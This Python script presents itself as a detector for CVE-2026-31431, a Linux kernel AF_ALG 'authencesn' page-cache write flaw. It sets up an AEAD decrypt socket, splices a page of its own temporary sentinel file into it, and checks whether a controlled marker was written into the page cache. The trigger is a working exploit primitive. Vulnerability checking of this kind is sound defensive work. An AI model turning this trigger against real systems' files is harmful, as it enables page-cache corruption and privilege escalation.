import errno
import os
import socket
import struct
import sys
import tempfile

AF_ALG                    = 38
SOL_ALG                   = 279
ALG_SET_KEY               = 1
ALG_SET_IV                = 2
ALG_SET_OP                = 3
ALG_SET_AEAD_ASSOCLEN     = 4
ALG_OP_DECRYPT            = 0
CRYPTO_AUTHENC_KEYA_PARAM = 1   # rtattr type from <crypto/authenc.h>

ALG_NAME = "authencesn(hmac(sha256),cbc(aes))"
PAGE     = 4096
ASSOCLEN = 8     # SPI(4) || seqno_lo(4)
CRYPTLEN = 16    # one AES block
TAGLEN   = 16    # truncated HMAC-SHA256
MARKER   = b"PWND"


def build_authenc_keyblob(authkey, enckey):
    # struct rtattr { u16 rta_len; u16 rta_type } || __be32 enckeylen || keys
    rtattr   = struct.pack("HH", 8, CRYPTO_AUTHENC_KEYA_PARAM)
    keyparam = struct.pack(">I", len(enckey))
    return rtattr + keyparam + authkey + enckey


def precheck():
    if not os.path.exists("/proc/crypto"):
        return "/proc/crypto missing"
    try:
        socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0).close()
    except OSError as e:
        return "AF_ALG socket family unavailable ({})".format(e.strerror)
    try:
        s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
        s.bind(("aead", ALG_NAME))
        s.close()
    except OSError as e:
        return "{!r} cannot be instantiated ({})".format(ALG_NAME, e.strerror)
    return None


def attempt_trigger(target_path):
    sentinel = (b"COPYFAIL-SENTINEL-UNCORRUPTED!!\n" * (PAGE // 32))[:PAGE]
    with open(target_path, "wb") as f:
        f.write(sentinel)

    # Populate page cache.
    fd_target = os.open(target_path, os.O_RDONLY)
    os.read(fd_target, PAGE)
    os.lseek(fd_target, 0, os.SEEK_SET)

    # Master socket: bind + key.
    master = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    master.bind(("aead", ALG_NAME))
    master.setsockopt(
        SOL_ALG, ALG_SET_KEY,
        build_authenc_keyblob(b"\x00" * 32, b"\x00" * 16),
    )
    op, _ = master.accept()

    aad = b"\x00" * 4 + MARKER
    cmsg = [
        (SOL_ALG, ALG_SET_OP,            struct.pack("I", ALG_OP_DECRYPT)),
        (SOL_ALG, ALG_SET_IV,            struct.pack("I", 16) + b"\x00" * 16),
        (SOL_ALG, ALG_SET_AEAD_ASSOCLEN, struct.pack("I", ASSOCLEN)),
    ]
    op.sendmsg([aad], cmsg, socket.MSG_MORE)

    pr, pw = os.pipe()
    try:
        # NOTE: os.splice is only available in Python 3.10+.
        # On Python 3.5 this will raise AttributeError.
        n = os.splice(fd_target, pw, CRYPTLEN + TAGLEN, offset_src=0)
        if n != CRYPTLEN + TAGLEN:
            raise RuntimeError("splice file->pipe short: {}".format(n))
        n = os.splice(pr, op.fileno(), n)
        if n != CRYPTLEN + TAGLEN:
            raise RuntimeError("splice pipe->op short: {}".format(n))
    except OSError as e:
        os.close(pr); os.close(pw)
        op.close(); master.close(); os.close(fd_target)
        if e.errno in (errno.EOPNOTSUPP, errno.ENOTSUP):
            raise RuntimeError(
                "splice into AF_ALG socket not supported on this kernel - "
                "the page-cache attack vector is not reachable here"
            ) from e
        raise

    try:
        op.recv(ASSOCLEN + CRYPTLEN + TAGLEN)
    except OSError as e:
        if e.errno not in (errno.EBADMSG, errno.EINVAL):
            raise

    op.close()
    master.close()
    os.close(pr)
    os.close(pw)

    os.lseek(fd_target, 0, os.SEEK_SET)
    after = os.read(fd_target, PAGE)
    os.close(fd_target)

    return after, sentinel


def kernel_in_affected_line():
    rel = os.uname().release.split("-")[0]
    parts = rel.split(".")
    try:
        major, minor = int(parts[0]), int(parts[1])
    except (ValueError, IndexError):
        return False
    return (major, minor) >= (6, 12)


def main():
    print("[*] CVE-2026-31431 detector  kernel={}  arch={}".format(
        os.uname().release, os.uname().machine))
    if not kernel_in_affected_line():
        print("[i] Kernel {} predates the affected 6.12/6.17/6.18 lines; "
              "trigger may not apply even if prerequisites match.".format(
                  os.uname().release))

    reason = precheck()
    if reason:
        print("[+] Precondition not met ({}). NOT vulnerable.".format(reason))
        return 0
    print("[+] AF_ALG + {!r} loadable - precondition met.".format(ALG_NAME))

    tmp = tempfile.mkdtemp(prefix="copyfail-")
    target = os.path.join(tmp, "sentinel.bin")
    try:
        after, sentinel = attempt_trigger(target)
    except Exception as e:
        print("[!] Trigger failed: {}: {}".format(type(e).__name__, e))
        return 1
    finally:
        try:
            os.remove(target)
            os.rmdir(tmp)
        except OSError:
            pass

    marker_off  = after.find(MARKER)
    marker_orig = sentinel.find(MARKER)
    diffs       = [i for i in range(PAGE) if after[i] != sentinel[i]]

    if marker_off >= 0 and marker_orig < 0:
        ctx = after[max(marker_off - 4, 0):marker_off + 12]
        print("[!] VULNERABLE to CVE-2026-31431.")
        print("[!]   Marker {!r} (AAD seqno_lo) landed in the spliced "
              "page-cache page at offset {}.".format(MARKER, marker_off))
        print("[!]   Surrounding bytes: {}  ({!r})".format(ctx.hex(), ctx))
        print("[!] Apply the upstream fix or block algif_aead immediately.")
        return 2

    if diffs:
        first = diffs[0]
        window = after[first:first + 16]
        print("[!] Page cache MODIFIED via in-place AEAD splice path "
              "({} bytes changed, first at offset {}).".format(
                  len(diffs), first))
        print("[!]   Window: {}".format(window.hex()))
        print("[!]   The controllable scratch-write marker did not land, but "
              "the kernel still allowed a page-cache page into the writable "
              "AEAD destination scatterlist.")
        print("[!]   Treat as VULNERABLE to the underlying bug class until "
              "a patched kernel is installed.")
        return 2

    print("[+] Page cache intact. NOT vulnerable on this kernel.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
